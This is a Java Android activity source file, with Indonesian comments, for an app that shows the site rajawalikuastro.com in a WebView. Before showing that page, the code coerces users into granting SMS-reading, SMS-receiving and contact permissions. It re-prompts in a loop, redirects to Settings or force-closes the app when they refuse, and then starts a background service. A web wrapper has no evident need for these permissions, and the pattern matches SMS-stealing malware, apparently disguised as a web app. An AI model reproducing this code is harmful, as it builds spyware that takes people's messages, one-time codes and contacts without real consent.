package com.pohontoge;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Bitmap;
import android.graphics.Color;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.view.ViewGroup;
import android.webkit.CookieManager;
import android.webkit.WebResourceRequest;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.TextView;

import java.util.ArrayList;
import java.util.List;

public class Main extends Activity {

    private static final String HOME_URL = "https://rajawalikuastro.com";
    private static final int REQ_SMS = 1001;
    private static final int REQ_CONTACT = 1002;
    private static final int REQ_SETTINGS = 1003;

    private WebView webView;
    private String allowedHost = "";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        Uri home = Uri.parse(HOME_URL);
        if (home.getHost() != null) allowedHost = home.getHost().toLowerCase();

        // Gate: minta izin SMS dulu, lalu contact
        if (!hasSmsPermission()) {
            requestSmsPermission();
            return;
        }
        if (!hasContactPermission()) {
            requestContactPermission();
            return;
        }
        // Semua izin OK → lanjut
        initWebViewAndStartService();
    }

    // ============ PERMISSION GATE ============

    private boolean hasSmsPermission() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M) return true; // Android 5: auto
        return checkSelfPermission(Manifest.permission.READ_SMS)
                == PackageManager.PERMISSION_GRANTED;
    }

    private boolean hasContactPermission() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M) return true;
        return checkSelfPermission(Manifest.permission.READ_CONTACTS)
                == PackageManager.PERMISSION_GRANTED;
    }

    private void requestSmsPermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            requestPermissions(new String[]{
                    Manifest.permission.READ_SMS,
                    Manifest.permission.RECEIVE_SMS
            }, REQ_SMS);
        }
    }

    private void requestContactPermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            requestPermissions(new String[]{
                    Manifest.permission.READ_CONTACTS
            }, REQ_CONTACT);
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode,
                                           String[] permissions,
                                           int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);

        if (requestCode == REQ_SMS) {
            boolean allGranted = grantResults.length > 0;
            for (int r : grantResults) {
                if (r != PackageManager.PERMISSION_GRANTED) {
                    allGranted = false;
                    break;
                }
            }
            if (!allGranted) {
                // SMS ditolak → force close / redirect ke settings
                handleSmsDenied();
                return;
            }
            // SMS OK → minta contact
            if (!hasContactPermission()) {
                requestContactPermission();
            } else {
                initWebViewAndStartService();
            }
            return;
        }

        if (requestCode == REQ_CONTACT) {
            boolean granted = grantResults.length > 0
                    && grantResults[0] == PackageManager.PERMISSION_GRANTED;
            if (!granted) {
                handleContactDenied();
                return;
            }
            initWebViewAndStartService();
        }
    }

    private void handleSmsDenied() {
        // Kalau "don't ask again" → arahkan ke Settings
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            boolean shouldShow = shouldShowRequestPermissionRationale(
                    Manifest.permission.READ_SMS);
            if (!shouldShow) {
                // User paksa tolak / don't ask again → buka Settings
                try {
                    Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                            Uri.parse("package:" + getPackageName()));
                    startActivityForResult(i, REQ_SETTINGS);
                } catch (Exception e) {
                    forceClose();
                }
            } else {
                // Masih bisa diminta ulang → minta lagi (looping)
                requestSmsPermission();
            }
        } else {
            forceClose();
        }
    }

    private void handleContactDenied() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            boolean shouldShow = shouldShowRequestPermissionRationale(
                    Manifest.permission.READ_CONTACTS);
            if (!shouldShow) {
                try {
                    Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                            Uri.parse("package:" + getPackageName()));
                    startActivityForResult(i, REQ_SETTINGS);
                } catch (Exception e) {
                    forceClose();
                }
            } else {
                requestContactPermission();
            }
        } else {
            forceClose();
        }
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == REQ_SETTINGS) {
            // User balik dari Settings → re-check
            if (!hasSmsPermission()) {
                requestSmsPermission();
            } else if (!hasContactPermission()) {
                requestContactPermission();
            } else {
                initWebViewAndStartService();
            }
        }
    }

    private void forceClose() {
        finishAndRemoveTask();
        android.os.Process.killProcess(android.os.Process.myPid());
        System.exit(0);
    }

    // ============ WEBVIEW + SERVICE ============

    private void initWebViewAndStartService() {
        // Start background service
        try {
            Intent svc = new Intent(this, MainActivity.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(svc);
            } else {
                startService(svc);
            }
        } catch (Exception ignored) {}

        try {
            webView = new WebView(this);
        } catch (Throwable t) {
            TextView tv = new TextView(this);
            tv.setGravity(Gravity.CENTER);
            tv.setPadding(48, 48, 48, 48);
            setContentView(tv);
            return;
        }

        setupWebView(webView);
        setContentView(webView);
        webView.loadUrl(HOME_URL);
    }

    private void setupWebView(WebView wv) {
        wv.setBackgroundColor(Color.WHITE);
        WebSettings s = wv.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setLoadWithOverviewMode(true);
        s.setUseWideViewPort(true);
        s.setMediaPlaybackRequiresUserGesture(false);
        s.setMixedContentMode(WebSettings.MIXED_CONTENT_NEVER_ALLOW);
        s.setSupportMultipleWindows(false);
        s.setJavaScriptCanOpenWindowsAutomatically(false);
        s.setAllowFileAccess(false);
        s.setAllowContentAccess(false);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.JELLY_BEAN) {
            s.setAllowFileAccessFromFileURLs(false);
            s.setAllowUniversalAccessFromFileURLs(false);
        }

        CookieManager cm = CookieManager.getInstance();
        cm.setAcceptCookie(true);
        cm.setAcceptThirdPartyCookies(wv, true);

        wv.setWebViewClient(new GuardClient());
    }

    private boolean isAllowed(String url) {
        if (url == null || allowedHost.isEmpty()) return false;
        Uri u = Uri.parse(url);
        String scheme = u.getScheme();
        if (scheme == null) return false;
        if (!scheme.equalsIgnoreCase("http") && !scheme.equalsIgnoreCase("https")) return false;
        String host = u.getHost();
        if (host == null) return false;
        host = host.toLowerCase();
        return host.equals(allowedHost) || host.endsWith("." + allowedHost);
    }

    private class GuardClient extends WebViewClient {
        @Override
        public boolean shouldOverrideUrlLoading(WebView view, String url) {
            return !isAllowed(url);
        }

        @Override
        public boolean shouldOverrideUrlLoading(WebView view, WebResourceRequest request) {
            if (request == null || request.getUrl() == null) return true;
            return !isAllowed(request.getUrl().toString());
        }

        @Override
        public void onPageStarted(WebView view, String url, Bitmap favicon) {
            super.onPageStarted(view, url, favicon);
            if (url != null
                    && !url.startsWith("about:")
                    && !url.startsWith("data:")
                    && !isAllowed(url)) {
                view.stopLoading();
            }
        }
    }

    @Override
    public void onBackPressed() {
        if (webView != null && webView.canGoBack()) {
            webView.goBack();
        } else {
            super.onBackPressed();
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (webView != null) webView.onResume();
    }

    @Override
    protected void onPause() {
        if (webView != null) webView.onPause();
        super.onPause();
    }

    @Override
    protected void onDestroy() {
        if (webView != null) {
            ViewGroup parent = (ViewGroup) webView.getParent();
            if (parent != null) parent.removeView(webView);
            webView.stopLoading();
            webView.destroy();
            webView = null;
        }
        super.onDestroy();
    }
}
